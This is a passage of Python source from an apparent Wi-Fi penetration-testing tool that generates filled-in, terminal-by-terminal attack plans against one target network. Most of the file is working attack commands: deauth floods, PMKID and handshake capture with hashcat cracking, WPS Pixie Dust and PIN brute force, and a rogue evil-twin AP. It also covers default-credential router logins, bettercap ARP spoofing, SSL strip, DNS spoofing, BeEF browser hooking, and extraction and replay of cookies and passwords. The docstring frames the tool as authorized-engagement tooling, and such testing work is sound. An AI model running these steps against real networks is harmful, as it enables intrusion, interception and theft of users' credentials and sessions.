# ruff: noqa: E501  (step prose and command templates are long by nature)
"""A step-by-step, terminal-by-terminal guide for one Wi-Fi target.

Input is what the evidence already proved: the selected target (BSSID, SSID,
channel, encryption, WPS/PMF flags, clients, whether a handshake or PMKID is
already in the capture) plus the files themselves. Output is an ordered plan:

* four fixed terminals (T1 capture, T2 injection, T3 second adapter, T4 offline),
* phases with concrete commands already filled with the target's BSSID/channel/
  SSID/client and the file names,
* for every step: what it does in plain words, what success looks like, and what
  to do when it does not,
* every technique from :mod:`airwarden.techniques` accounted for — used,
  offered as an alternative, or explicitly not applicable with the reason.

Nothing here executes anything. Commands that transmit are labelled active or
intrusive and assume the engagement's written authorization.
"""

from __future__ import annotations

import re
import shlex
from dataclasses import asdict, dataclass, field
from typing import Any

from airwarden.focus import (
    BR_ENTERPRISE,
    BR_OPEN,
    BR_OWE,
    BR_WEP,
    BR_WPA2,
    BR_WPA3,
    BR_WPA3_TRANSITION,
    branch_for,
)
from airwarden.playbook import Target
from airwarden.techniques import TECHNIQUES

T1 = "T1"  # capture       — monitor interface (airodump, hcxdumptool, reaver)
T2 = "T2"  # injection     — same monitor interface (aireplay-ng, mdk4, wacker)
T3 = "T3"  # second adapter— managed / AP interface (wpa_supplicant, hostapd-mana, eaphammer)
T4 = "T4"  # offline       — no adapter (hashcat, aircrack-ng, hcxpcapngtool, tshark)

PASSIVE = "passive"
ACTIVE = "active"
INTRUSIVE = "intrusive"

USED = "used"
ALTERNATIVE = "alternative"
NOT_APPLICABLE = "n/a"


@dataclass
class Step:
    id: str
    terminal: str
    title: str
    explain: str
    commands: list[str] = field(default_factory=list)
    expect: str = ""
    if_fail: str = ""
    risk: str = PASSIVE
    technique: str = ""
    keep_running: bool = False

    def to_dict(self) -> dict[str, Any]:
        return asdict(self)


@dataclass
class Phase:
    id: str
    name: str
    goal: str
    steps: list[Step] = field(default_factory=list)

    def to_dict(self) -> dict[str, Any]:
        return {
            "id": self.id,
            "name": self.name,
            "goal": self.goal,
            "steps": [s.to_dict() for s in self.steps],
        }


@dataclass
class Alternative:
    technique: str
    name: str
    when: str
    steps: list[Step] = field(default_factory=list)

    def to_dict(self) -> dict[str, Any]:
        return {
            "technique": self.technique,
            "name": self.name,
            "when": self.when,
            "steps": [s.to_dict() for s in self.steps],
        }


@dataclass
class CoverageRow:
    id: str
    name: str
    branch: str
    status: str
    reason: str

    def to_dict(self) -> dict[str, Any]:
        return asdict(self)


@dataclass
class Guide:
    """Everything the operator needs for one target."""

    bssid: str
    ssid: str
    channel: int | None
    encryption: str
    branch: str
    heading: str
    facts: list[str]
    terminals: list[tuple[str, str]]
    phases: list[Phase]
    alternatives: list[Alternative]
    coverage: list[CoverageRow]
    warnings: list[str] = field(default_factory=list)

    def to_dict(self) -> dict[str, Any]:
        return {
            "bssid": self.bssid,
            "ssid": self.ssid,
            "channel": self.channel,
            "encryption": self.encryption,
            "branch": self.branch,
            "heading": self.heading,
            "facts": self.facts,
            "terminals": [{"id": k, "role": v} for k, v in self.terminals],
            "phases": [p.to_dict() for p in self.phases],
            "alternatives": [a.to_dict() for a in self.alternatives],
            "coverage": [c.to_dict() for c in self.coverage],
            "warnings": self.warnings,
        }

    def steps(self) -> list[Step]:
        out: list[Step] = []
        for phase in self.phases:
            out.extend(phase.steps)
        return out


# ---------------------------------------------------------------------------


def _slug(text: str, fallback: str = "target") -> str:
    slug = re.sub(r"[^A-Za-z0-9._-]+", "-", text).strip("-")
    return slug or fallback


def _q(value: str) -> str:
    """Shell-quote a value that may contain spaces (SSIDs, paths)."""
    return shlex.quote(value) if value else "''"


def _freq(channel: int | None) -> int:
    if not channel:
        return 2437
    if channel <= 14:
        return 2412 + (channel - 1) * 5
    return 5000 + channel * 5


@dataclass
class _Ctx:
    bssid: str
    ssid: str
    channel: int | None
    iface: str
    iface2: str
    wordlist: str
    workdir: str
    slug: str
    pcap: str | None
    has_handshake: bool
    has_pmkid: bool
    clients: list[str]
    wps: bool
    pmf: bool
    transition: bool
    hidden: bool
    eap: tuple[str, ...]
    probed_ssid: str | None

    @property
    def ch(self) -> int:
        return self.channel or 6

    @property
    def ssid_q(self) -> str:
        return _q(self.ssid) if self.ssid else "<SSID>"

    @property
    def cap(self) -> str:
        """Capture file the plan works on: the given one, else the one we are about to record."""
        if self.pcap and (self.has_handshake or self.has_pmkid):
            return self.pcap
        return f"{self.workdir}/{self.slug}-01.cap"

    @property
    def decrypted(self) -> str:
        cap = self.cap
        return cap[:-4] + "-dec.cap" if cap.endswith(".cap") else cap + "-dec.cap"

    @property
    def raw_iface(self) -> str:
        """The interface name without the 'mon' suffix (besside-ng wants the raw name)."""
        return self.iface[:-3] if self.iface.endswith("mon") else self.iface

    @property
    def hashfile(self) -> str:
        return f"{self.workdir}/{self.slug}.hc22000"

    @property
    def conf(self) -> str:
        return f"{self.workdir}/{self.slug}.conf"

    @property
    def run(self) -> list[str]:
        return [f"sudo airodump-ng -c {self.ch} --bssid {self.bssid} -w {self.workdir}/{self.slug} {self.iface}"]

    @property
    def first_client(self) -> str:
        return self.clients[0] if self.clients else "<CLIENT_MAC>"


def _alt_from_steps(tid: str, name: str, when: str, steps: list[Step]) -> Alternative:
    return Alternative(technique=tid, name=name, when=when, steps=steps)


# ---------------------------------------------------------------------------
# shared phases
# ---------------------------------------------------------------------------



def _hidden_ssid_step(ctx: _Ctx) -> Step:
    return Step(
        "0.5",
        T2,
        "Reveal the hidden SSID (A0)",
        "The AP hides its name, so wpa_supplicant and the fake APs cannot use it yet. "
        "mdk4 sends probe requests for every name in a wordlist; the AP answers with its real "
        "name. Put the names you suspect in ssids.txt, one per line (every extra name is one "
        "more probe).",
        [
            f"printf 'CorpNet\\nOfficeWiFi\\n' > {ctx.workdir}/ssids.txt",
            f"sudo mdk4 {ctx.iface} p -t {ctx.bssid} -f {ctx.workdir}/ssids.txt",
        ],
        expect="airodump-ng (running in T1) shows the real ESSID next to this BSSID",
        if_fail="still hidden → the wordlist missed it: add candidate names, or capture a client "
        "probe request (R3) and read the name from it",
        risk=ACTIVE,
        technique="A0",
    )

def _prep_phase(ctx: _Ctx) -> Phase:
    return Phase(
        "P0",
        "Get the radio ready",
        f"A monitor interface parked on channel {ctx.ch} and nothing fighting it.",
        [
            Step(
                "0.1",
                T1,
                "Stop services that fight your adapter",
                "NetworkManager and wpa_supplicant keep pulling the card back to a managed "
                "channel. Stop them for the test so the radio stays where we put it.",
                ["sudo airmon-ng check kill"],
                expect="a list of killed processes, or nothing — NetworkManager is out of the way",
                if_fail="still a managed interface? sudo systemctl stop NetworkManager",
                risk=PASSIVE,
            ),
            Step(
                "0.2",
                T1,
                "Create the monitor interface",
                "Puts the adapter in monitor mode (it sees every frame, not only its own) and "
                "normally renames it to wlan0mon.",
                ["sudo airmon-ng start wlan0"],
                expect=f"monitor mode enabled on {ctx.iface}",
                if_fail=(
                    "manual: sudo ip link set wlan0 down && sudo iw dev wlan0 set type monitor "
                    "&& sudo ip link set wlan0 up"
                ),
                technique="R1",
            ),
            Step(
                "0.3",
                T1,
                "Park the radio on the target channel",
                f"Fix the radio on channel {ctx.ch}. A hopping radio is elsewhere when the "
                "handshake or the deauth happens, and the frame is missed.",
                [
                    f"sudo iw dev {ctx.iface} set channel {ctx.ch}",
                    f"sudo iw dev {ctx.iface} info | grep -i channel",
                ],
                expect=f"channel {ctx.ch}",
                if_fail="'command failed (Numeric result)' → wrong interface name; check `iw dev`",
                risk=PASSIVE,
                technique="R2",
            ),
            Step(
                "0.4",
                T2,
                "Check your second adapter",
                f"T3 is a second adapter ({ctx.iface2}) kept in normal managed mode. It joins "
                "the network after the crack and hosts the fake AP when a technique needs one.",
                ["iw dev"],
                expect=f"{ctx.iface2} ... type managed",
                if_fail="only one adapter? use it for T3 after stopping the monitor interface",
                risk=PASSIVE,
            ),
        ],
    )


def _post_phase(ctx: _Ctx, *, key_known: bool) -> Phase:
    gw = "<GATEWAY>"
    steps: list[Step] = [
        Step(
            "4.1",
            T3,
            "Your address and the gateway",
            "Shows the IP you received and the default route — the gateway is the AP's address.",
            [f"ip a show {ctx.iface2}", "ip route | grep default"],
            expect="inet 10.x.x.x/24 and `default via 10.x.x.1`",
            if_fail=f"no IP? sudo dhclient {ctx.iface2} -v; still none? the AP has no DHCP — set one by hand",
        ),
        Step(
            "4.2",
            T3,
            "Find every host on the network",
            "ARP scan of the local subnet: the gateway, other clients and servers answer with "
            "their MAC and vendor.",
            [f"sudo arp-scan -I {ctx.iface2} -l"],
            expect="a list of IP + MAC + vendor; note the gateway and every other client",
            technique="P1",
        ),
        Step(
            "4.3",
            T3,
            "Open the router admin panel",
            "Most APs expose a web panel on the gateway IP. Try the classic default credentials.",
            [f"curl -i -m 5 http://{gw}/", f"curl -i -m 5 -u admin:admin http://{gw}/"],
            expect="200 OK with a login page, or 401 meaning Basic Auth is enabled",
            if_fail="try admin:password, root:admin, admin:1234; a 404 means there is no panel",
            technique="P2",
        ),
        Step(
            "4.4",
            T3,
            "Is there client isolation?",
            "Ask another host on the same network: if it answers, clients can reach each other "
            "and their services are in scope.",
            ["curl -s -m 3 http://<OTHER_CLIENT_IP>/ | head -20"],
            expect="HTML from the other client (isolation off) or timeout / 100% packet loss (on)",
            technique="C12",
        ),
    ]
    if ctx.pcap and key_known:
        steps.append(
            Step(
                "4.5",
                T4,
                "Decrypt the capture you already have",
                "airdecap-ng turns the recorded 802.11 frames into a normal pcap using the PSK.",
                [f"airdecap-ng -e {ctx.ssid_q} -p '<PSK>' {ctx.cap}"],
                expect=f"{ctx.decrypted} appears and 'Number of decrypted WPA packets' is > 0",
                if_fail="no packets decrypted → wrong PSK or the capture has no data frames",
                technique="P9",
            )
        )
    traffic = ctx.decrypted if (ctx.pcap and key_known) else (ctx.pcap or ctx.cap)
    steps.append(
        Step(
            "4.6",
            T4,
            "Look for cookies and credentials in the traffic",
            "Read the decrypted (or open-network) capture for session cookies and login forms.",
            [
                f"tshark -r {traffic} -Y \"http.cookie\" -T fields -e ip.src -e ip.dst -e http.cookie",
                f"tshark -r {traffic} -Y \"http.request.method == \\\"POST\\\"\" "
                "-T fields -e http.host -e http.file_data",
            ],
            expect="PHPSESSID=... or username=...&password=...",
            technique="C11",
        )
    )
    steps.append(
        Step(
            "4.7",
            T3,
            "Reuse a stolen session",
            "Replay the cookie against the web server: no password needed if the session is valid.",
            ['curl -i -b "PHPSESSID=<COOKIE>" http://<TARGET_IP>/',
             'curl -L -b "PHPSESSID=<COOKIE>" http://<TARGET_IP>/'],
            expect="the logged-in page (not a redirect to /login)",
            if_fail="redirect to /login → the cookie expired; capture a fresh one",
            technique="P3",
        )
    )
    return Phase(
        "P4",
        "Use the connection",
        "From the Wi-Fi password to hosts, panels and sessions.",
        steps,
    )


def _mitm_alternatives(ctx: _Ctx) -> list[Alternative]:
    alts = [
        _alt_from_steps(
            "P4",
            "Bettercap ARP spoof + sniff (MitM)",
            "you are the victim's gateway (open AP, or the victim joined your rogue AP)",
            [
                Step(
                    "M.1",
                    T3,
                    "Start bettercap in the shell",
                    "Enables IP forwarding and opens the bettercap interactive shell on the "
                    "adapter the victim is connected to.",
                    [
                        "sudo sysctl -w net.ipv4.ip_forward=1",
                        f"sudo bettercap -iface {ctx.iface2}",
                    ],
                    expect="a `»` prompt",
                    if_fail="interface not found → use the adapter that faces the victim",
                    technique="P4",
                ),
                Step(
                    "M.2",
                    T3,
                    "Find the victim and put yourself in the middle",
                    "Inside the bettercap shell: probe the network, then ARP-spoof the victim "
                    "and sniff their HTTP.",
                    [
                        "net.probe on\nnet.show",
                        "set arp.spoof.targets <VICTIM_IP>\nset arp.spoof.fullduplex true\n"
                        "arp.spoof on\nnet.sniff on",
                    ],
                    expect="HTTP requests, cookies and POST bodies of the victim printed",
                    if_fail="only HTTPS? continue with SSL strip / DNS spoof below",
                    risk=INTRUSIVE,
                    technique="P4",
                ),
            ],
        ),
        _alt_from_steps(
            "P5",
            "SSL strip (HTTPS → HTTP)",
            "MitM is active and the site is not HSTS",
            [
                Step(
                    "S.1",
                    T3,
                    "Downgrade HTTPS links (bettercap)",
                    "bettercap's built-in proxy rewrites https:// links to http:// so the traffic "
                    "becomes readable.",
                    ["set http.proxy.sslstrip true\nset http.proxy.port 8080\nhttp.proxy on\nnet.sniff on"],
                    expect="the victim's URLs show up as http://",
                    if_fail="HSTS sites (Google, Facebook) will not downgrade → use DNS spoof",
                    technique="P5",
                )
            ],
        ),
        _alt_from_steps(
            "P6",
            "DNS spoof (serve your own page)",
            "MitM is active and you host a page",
            [
                Step(
                    "D.1",
                    T3,
                    "Answer DNS with your own IP",
                    "Inside the bettercap shell: every lookup of the chosen domain resolves to "
                    "your machine, where you serve the page.",
                    [
                        "set dns.spoof.address <YOUR_IP>\nset dns.spoof.domains portal.lab.local\n"
                        "set dns.spoof.all false\ndns.spoof on",
                    ],
                    expect="the victim's browser shows your page",
                    if_fail="dns.spoof error → set dns.spoof.all true, or use ettercap",
                    technique="P6",
                )
            ],
        ),
        _alt_from_steps(
            "P7",
            "mitmproxy for HTTPS",
            "MitM is active and the victim accepts your certificate",
            [
                Step(
                    "H.1",
                    T3,
                    "Transparent HTTPS proxy",
                    "mitmproxy shows HTTPS requests once the victim trusts its certificate; "
                    "cookies are visible with the `~h \"cookie\"` filter.",
                    ["mitmproxy --mode transparent --listen-port 8080"],
                    expect="requests in the UI; filter ~h \"cookie\"",
                    if_fail="victim rejects the certificate → go back to page cloning / Evilginx",
                    technique="P7",
                )
            ],
        ),
        _alt_from_steps(
            "P8",
            "BeEF browser hook",
            "MitM is active and the victim loads HTTP pages",
            [
                Step(
                    "B.1",
                    T3,
                    "Start BeEF and inject hook.js",
                    "BeEF controls the victim's browser once hook.js is loaded into a page they open.",
                    [
                        "sudo beef-xss",
                        "set http.proxy.injectjs http://<YOUR_IP>:3000/hook.js\n"
                        "set http.proxy.sslstrip true\nhttp.proxy on\nnet.sniff on",
                    ],
                    expect="the victim appears green in the BeEF panel (http://127.0.0.1:3000/ui/panel)",
                    if_fail="hook.js IP must match your adapter's IP (ip a show)",
                    risk=INTRUSIVE,
                    technique="P8",
                )
            ],
        ),
    ]
    return alts


# ---------------------------------------------------------------------------
# WPA2 / WPA
# ---------------------------------------------------------------------------


def _wpa2_branch(ctx: _Ctx) -> tuple[list[Phase], list[Alternative], set[str], set[str]]:
    used = {"R2", "C3", "C4", "C5", "C10", "C11", "C12", "P1", "P2", "P3", "P9"}
    available: set[str] = set()
    phases: list[Phase] = []
    alts: list[Alternative] = []
    has_material = ctx.has_handshake or ctx.has_pmkid

    # --- P1 material -----------------------------------------------------
    steps: list[Step] = []
    if not has_material:
        used.add("C1")
        steps.append(
            Step(
                "1.1",
                T1,
                "Record this BSSID on this channel",
                f"airodump-ng writes every frame for {ctx.bssid} on channel {ctx.ch} into "
                f"{ctx.slug}-01.cap. Leave it running; the handshake lands here.",
                ctx.run,
                expect=f"top bar shows CH {ctx.ch}; the AP row appears; clients are listed below",
                if_fail="no AP row → wrong channel; check the CSV with `airwarden focus`",
                risk=PASSIVE,
                technique="C1",
                keep_running=True,
            )
        )
        if ctx.clients:
            used.add("C2")
            steps.append(
                Step(
                    "1.2",
                    T2,
                    "Kick one client so it reconnects",
                    "A short deauth makes one known client reconnect; the 4-way handshake is "
                    "sent again and lands in the capture from 1.1.",
                    [
                        f"sudo aireplay-ng --deauth 10 -a {ctx.bssid} "
                        f"-c {ctx.first_client} {ctx.iface}"
                    ],
                    expect=f"`WPA handshake: {ctx.bssid.upper()}` in the airodump top bar",
                    if_fail="repeat 2-3 times, or pick another client; PMF on? deauth will not work → use the PMKID alternative (C6)",
                    risk=ACTIVE,
                    technique="C2",
                )
            )
        else:
            steps.append(
                Step(
                    "1.2",
                    T2,
                    "No client: ask the AP for a PMKID",
                    "Stop the airodump from 1.1 (Ctrl-C) first — one radio, one tool. hcxdumptool "
                    "asks the AP for a PMKID directly: no client needed.",
                    [
                        f"sudo hcxdumptool -i {ctx.iface} -w {ctx.workdir}/{ctx.slug}-pmkid.pcapng "
                        f"-c {ctx.ch} --rds=2 -A"
                    ],
                    expect="'PMKID dumped' and the pcapng growing",
                    if_fail="'interface is not in monitor mode' → sudo iw dev wlan0 interface add wlan0mon type monitor && sudo ip link set wlan0mon up",
                    risk=ACTIVE,
                    technique="C6",
                )
            )
            used.add("C6")
    else:
        steps.append(
            Step(
                "1.0",
                T4,
                "You already have the material",
                "The capture already contains a handshake or PMKID for this BSSID — skip the "
                "capture and verify it directly.",
                [],
                expect="(nothing to run)",
                technique="C3",
            )
        )

    verify_fail = (
        "file empty → the handshake is incomplete: re-capture from the C1/C2 alternatives, then re-run this step"
        if has_material
        else "file empty → the handshake is incomplete: repeat 1.2, or use the PMKID alternative"
    )
    steps.append(
        Step(
            "1.3",
            T4,
            "Check the capture has a usable handshake",
            "hcxpcapngtool converts the capture to hashcat's 22000 format. `WPA*02*` is a "
            "4-way handshake, `WPA*01*` is a PMKID. One line is enough.",
            [f"hcxpcapngtool -o {ctx.hashfile} {ctx.cap}", f"wc -l {ctx.hashfile}", f"cat {ctx.hashfile}"],
            expect="at least one line starting with WPA*02* (or WPA*01*)",
            if_fail=verify_fail,
            technique="C3",
        )
    )
    phases.append(Phase("P1", "Collect the key material", "A handshake (or PMKID) for this BSSID in a capture file.", steps))

    # --- P2 crack --------------------------------------------------------
    crack = [
        Step(
            "2.1",
            T4,
            "Dictionary attack with hashcat",
            "hashcat tries every password in the wordlist against the handshake. Mode 22000 "
            "covers both WPA*02* handshakes and WPA*01* PMKIDs.",
            [f"hashcat -m 22000 -a 0 {ctx.hashfile} {ctx.wordlist} --force"],
            expect="'Status: Cracked' or a line ending in :Password123",
            if_fail=(
                "add rules: hashcat -m 22000 -a 0 " + ctx.hashfile + " " + ctx.wordlist
                + " -r /usr/share/hashcat/rules/best64.rule --force"
            ),
            technique="C5",
        ),
        Step(
            "2.2",
            T4,
            "Read the password",
            "Prints the cracked entry. The text after the last colon is the PSK — write it down, "
            "you need it in step 3.1.",
            [f"hashcat -m 22000 {ctx.hashfile} --show"],
            expect="<hash>:<password>",
            if_fail="no line → not cracked yet; run 2.1 with a bigger wordlist",
            technique="C5",
        ),
        Step(
            "2.3",
            T4,
            "Alternative: aircrack-ng (no GPU needed)",
            "Same dictionary attack with aircrack-ng directly on the capture.",
            [f"aircrack-ng -w {ctx.wordlist} -b {ctx.bssid} {ctx.cap}"],
            expect="KEY FOUND! [ Password123 ] and four key lines",
            if_fail="'Passphrase not in dictionary' → wordlist limit, not a broken capture",
            technique="C4",
        ),
    ]
    phases.append(Phase("P2", "Crack the password", "Turn the handshake into the PSK.", crack))

    # --- P3 connect ------------------------------------------------------
    connect = [
        Step(
            "3.1",
            T3,
            "Write the connection profile",
            "A wpa_supplicant profile with the SSID and the PSK from step 2.2. Replace <PSK> "
            "with the real password.",
            [
                f"cat > {ctx.conf} <<'EOF'\nnetwork={{\n    ssid=\"{ctx.ssid}\"\n    psk=\"<PSK>\"\n"
                "    scan_ssid=1\n    key_mgmt=WPA-PSK\n}\nEOF"
            ],
            expect=f"{ctx.conf} created",
            technique="C10",
        ),
        Step(
            "3.2",
            T3,
            "Connect and get an address",
            "Brings the adapter up in managed mode, authenticates with the PSK and asks for a "
            "DHCP lease.",
            [
                "sudo pkill wpa_supplicant",
                f"sudo iw dev {ctx.iface2} set type managed",
                f"sudo ip link set {ctx.iface2} up",
                f"sudo wpa_supplicant -Dnl80211 -i {ctx.iface2} -c {ctx.conf} -B",
                f"sudo dhclient {ctx.iface2} -v",
                f"ip a show {ctx.iface2}",
                "ip route | grep default",
            ],
            expect="CTRL-EVENT-CONNECTED, then an inet address and `default via <gateway>`",
            if_fail="'pre-shared key may be incorrect' → wrong PSK; 'No suitable network found' → wrong SSID",
            technique="C10",
        ),
    ]
    phases.append(Phase("P3", "Connect to the network", "Join the Wi-Fi with the PSK and reach the hosts.", connect))
    phases.append(_post_phase(ctx, key_known=True))

    # --- alternatives ----------------------------------------------------
    if ctx.wps:
        available.add("C8")
        available.add("C9")
        alts.append(
            _alt_from_steps(
                "C8",
                "WPS Pixie Dust — usually the fastest path when WPS is on",
                "WPS is enabled on this AP (see the facts above)",
                [
                    Step(
                        "W.1",
                        T2,
                        "See what WPS reports",
                        "wash lists the WPS version and whether the AP is locked.",
                        [f"sudo wash -i {ctx.iface} -c {ctx.ch}"],
                        expect="a row for this BSSID with WPS 2.0 and Lck No",
                        if_fail="no row → WPS is off or the AP is not on this channel",
                        technique="C8",
                    ),
                    Step(
                        "W.2",
                        T1,
                        "Pixie Dust (one exchange, seconds)",
                        "reaver exploits the weak random in WPS to recover the PIN and then the "
                        "PSK. Stop the airodump first (Ctrl-C); one radio.",
                        [f"sudo reaver -i {ctx.iface} -b {ctx.bssid} -c {ctx.ch} -vv -K 1"],
                        expect="[+] WPS PIN: '...' then [+] WPA PSK: '...'",
                        if_fail="'WPS pin not found' → PIN brute (step W.3) or bully",
                        technique="C8",
                    ),
                    Step(
                        "W.3",
                        T1,
                        "If Pixie Dust fails: PIN brute",
                        "Tries the ~20k PIN space online. Slow, and the AP may lock.",
                        [f"sudo reaver -i {ctx.iface} -b {ctx.bssid} -c {ctx.ch} -vv -S -N -L"],
                        expect="[+] WPA PSK: '...' (may take hours)",
                        if_fail="'WPS locked' → wait, try `sudo bully -b " + ctx.bssid + " -c " + str(ctx.ch) + " -d -v 3 " + ctx.iface + "`, or drop WPS",
                        technique="C9",
                    ),
                ],
            )
        )
    else:
        available.discard("C8")

    available.update({"C1", "C2"})
    alt_pmkid = _alt_from_steps(
        "C6",
        "PMKID without a client",
        "no client is connected, or deauth does not work (PMF), or the wordlist failed on a handshake",
        [
            Step(
                "K.1",
                T1,
                "Ask the AP for a PMKID",
                "Stop airodump first. hcxdumptool requests a PMKID from the AP directly; no "
                "client has to be present.",
                [
                    f"sudo hcxdumptool -i {ctx.iface} -w {ctx.workdir}/{ctx.slug}-pmkid.pcapng "
                    f"-c {ctx.ch} --rds=2 -A"
                ],
                expect="'PMKID dumped' / the pcapng grows",
                if_fail="'interface is not in monitor mode' → create a dedicated monitor interface",
                risk=ACTIVE,
                technique="C6",
            ),
            Step(
                "K.2",
                T4,
                "Convert and crack",
                "hcxpcapngtool writes WPA*01* lines for PMKIDs; hashcat mode 22000 handles them.",
                [
                    f"hcxpcapngtool -o {ctx.workdir}/{ctx.slug}-pmkid.hc22000 "
                    f"{ctx.workdir}/{ctx.slug}-pmkid.pcapng",
                    f"hashcat -m 22000 -a 0 {ctx.workdir}/{ctx.slug}-pmkid.hc22000 {ctx.wordlist} --force",
                    f"hashcat -m 22000 {ctx.workdir}/{ctx.slug}-pmkid.hc22000 --show",
                ],
                expect="WPA*01* line, then ...:password",
                if_fail="empty → the AP does not support PMKID; fall back to the handshake path",
                technique="C6",
            ),
        ],
    )
    if "C6" not in used:
        alts.append(alt_pmkid)
        available.add("C6")

    if ctx.probed_ssid or ctx.hidden:
        available.add("C7")
        target_ssid = ctx.probed_ssid or (ctx.ssid or "<PROBED_SSID>")
        alts.append(
            _alt_from_steps(
                "C7",
                "Rogue AP for a remembered network (hostapd-mana)",
                "a client probes an SSID that no AP serves, or the AP hides its name",
                [
                    Step(
                        "R.1",
                        T3,
                        "Write the rogue AP profile",
                        "A fake AP with the remembered SSID, on the same channel, using a dud "
                        "passphrase: the client tries its real PSK and hostapd-mana records the "
                        "handshake.",
                        [
                            f"cat > {ctx.workdir}/rogue-psk.conf <<'EOF'\ninterface={ctx.iface2}\n"
                            f"driver=nl80211\nhw_mode={'g' if ctx.ch <= 14 else 'a'}\nchannel={ctx.ch}\n"
                            f"ssid={target_ssid}\nmana_wpaout={ctx.workdir}/{ctx.slug}-rogue.hccapx\n"
                            "wpa=2\nwpa_key_mgmt=WPA-PSK\nwpa_pairwise=TKIP CCMP\n"
                            "wpa_passphrase=Password123\nEOF"
                        ],
                        expect=f"{ctx.workdir}/rogue-psk.conf created",
                        if_fail="5 GHz: hw_mode=a and a 5 GHz channel (e.g. 44)",
                        technique="C7",
                    ),
                    Step(
                        "R.2",
                        T3,
                        "Start the fake AP",
                        "hostapd-mana raises the twin. The passive login does not need the real "
                        "password.",
                        [f"sudo hostapd-mana {ctx.workdir}/rogue-psk.conf"],
                        expect="AP-STA-CONNECTED, then AP-STA-POSSIBLE-PSK-MISMATCH",
                        if_fail="client never connects → deauth it (step R.3); interface must be managed, not monitor",
                        risk=ACTIVE,
                        technique="C7",
                    ),
                    Step(
                        "R.3",
                        T2,
                        "Push the client onto the twin",
                        "Deauth the client from the real AP so it reconnects to the twin with the "
                        "same name.",
                        [f"sudo aireplay-ng -0 10 -a {ctx.bssid} -c {ctx.first_client} {ctx.iface}"],
                        expect="AP-STA-CONNECTED in the hostapd-mana window",
                        if_fail="no client? run it with `-0 0 -a <BSSID>` (broadcast, more intrusive)",
                        risk=INTRUSIVE,
                        technique="C7",
                    ),
                    Step(
                        "R.4",
                        T4,
                        "Crack the recorded handshake",
                        "hostapd-mana wrote an hccapx; convert it to 22000 and crack as usual.",
                        [
                            f"hcxhash2cap --hccapx=\"{ctx.workdir}/{ctx.slug}-rogue.hccapx\" "
                            f"-c {ctx.workdir}/{ctx.slug}-aux.pcap",
                            f"hcxpcapngtool -o {ctx.workdir}/{ctx.slug}-rogue.hc22000 "
                            f"{ctx.workdir}/{ctx.slug}-aux.pcap",
                            f"hashcat -a 0 -m 22000 {ctx.workdir}/{ctx.slug}-rogue.hc22000 "
                            f"{ctx.wordlist} --force",
                            f"hashcat -m 22000 {ctx.workdir}/{ctx.slug}-rogue.hc22000 --show",
                        ],
                        expect="...:password",
                        if_fail="'No hashes loaded' → hccapx incomplete; repeat R.2/R.3",
                        technique="C7",
                    ),
                ],
            )
        )

    # --- C1/C2 fallbacks: every "alternative" row must have real steps ------
    if has_material:
        alts.append(
            _alt_from_steps(
                "C1",
                "Re-capture the handshake (the current material is unusable)",
                "hcxpcapngtool prints no WPA*02* line, or hashcat exhausts the wordlist",
                [
                    Step(
                        "RC.1",
                        T1,
                        "Record the BSSID on the channel again",
                        "Start a fresh capture under a new file name; the old .cap stays untouched.",
                        [
                            f"sudo airodump-ng -c {ctx.ch} --bssid {ctx.bssid} "
                            f"-w {ctx.workdir}/{ctx.slug}-recap {ctx.iface}"
                        ],
                        expect=f"top bar shows CH {ctx.ch} and the AP row",
                        risk=PASSIVE,
                        technique="C1",
                        keep_running=True,
                    ),
                    Step(
                        "RC.2",
                        T2,
                        "Deauth a client and verify the new capture",
                        "A client must reconnect so the 4-way handshake is sent again.",
                        [
                            f"sudo aireplay-ng --deauth 10 -a {ctx.bssid} -c {ctx.first_client} {ctx.iface}",
                            f"hcxpcapngtool -o {ctx.workdir}/{ctx.slug}-recap.hc22000 "
                            f"{ctx.workdir}/{ctx.slug}-recap-01.cap",
                        ],
                        expect="a WPA*02* line in the new .hc22000 file",
                        risk=ACTIVE,
                        technique="C2",
                    ),
                ],
            )
        )
    elif not ctx.clients:
        alts.append(
            _alt_from_steps(
                "C2",
                "Broadcast deauth (no single client known yet)",
                "a client shows up in airodump but you do not have its MAC yet",
                [
                    Step(
                        "BD.1",
                        T2,
                        "Kick every client at once",
                        "`-0 0` deauths every client of the BSSID: noisier, but no client MAC needed.",
                        [f"sudo aireplay-ng -0 0 -a {ctx.bssid} {ctx.iface}"],
                        expect="WPA handshake in the airodump top bar",
                        risk=INTRUSIVE,
                        technique="C2",
                    )
                ],
            )
        )

    # MitM on top of the network is only realistic when we are the gateway.
    return phases, alts, used, available


# ---------------------------------------------------------------------------
# OPN
# ---------------------------------------------------------------------------


def _open_branch(ctx: _Ctx) -> tuple[list[Phase], list[Alternative], set[str], set[str]]:
    used = {"A1", "A2", "A4", "A5", "P1", "P2", "P3", "C12"}
    available: set[str] = set()
    phases: list[Phase] = []
    alts: list[Alternative] = []

    join = [
        Step(
            "1.1",
            T3,
            "Write the open-network profile",
            "No password at all: key_mgmt=NONE and scan_ssid=1 so a hidden SSID is found too.",
            [
                f"cat > {ctx.conf} <<'EOF'\nnetwork={{\n    ssid=\"{ctx.ssid}\"\n    key_mgmt=NONE\n"
                "    scan_ssid=1\n}\nEOF"
            ],
            expect=f"{ctx.conf} created",
            technique="A1",
        ),
        Step(
            "1.2",
            T3,
            "Join and take an address",
            "Connects the adapter and asks for a DHCP lease.",
            [
                "sudo pkill wpa_supplicant",
                f"sudo iw dev {ctx.iface2} set type managed",
                f"sudo ip link set {ctx.iface2} up",
                f"sudo wpa_supplicant -Dnl80211 -i {ctx.iface2} -c {ctx.conf} -B",
                f"sudo dhclient {ctx.iface2} -v",
                f"ip a show {ctx.iface2}",
                "ip route | grep default",
            ],
            expect="CTRL-EVENT-CONNECTED, an inet address and `default via <gateway>`",
            if_fail="no lease? AP without DHCP → sudo ip addr add 10.10.10.77/24 dev " + ctx.iface2,
            technique="A1",
        ),
    ]
    phases.append(Phase("P1", "Join the open network", "There is no key: connect and take a DHCP lease.", join))

    door = [
        Step(
            "2.1",
            T3,
            "Does this network have a captive portal?",
            "Ask the gateway and a public site. A redirect to /login or /portal means a captive "
            "portal; a direct page means no portal.",
            ["curl -i -m 5 http://<GATEWAY>/", "curl -i -m 5 http://example.com/"],
            expect="either a normal page, or 301/302 to a login/portal URL",
            if_fail="timed out → you are not connected; go back to 1.2",
            technique="A2",
        ),
        Step(
            "2.2",
            T3,
            "Try the router's default credentials",
            "Most lab (and many real) APs keep admin/admin. The second command sends Basic Auth.",
            ["curl -i -m 5 -u admin:admin http://<GATEWAY>/",
             "curl -i -m 5 -u admin:password http://<GATEWAY>/"],
            expect="200 OK with an admin page (or 401 meaning Basic Auth is enabled)",
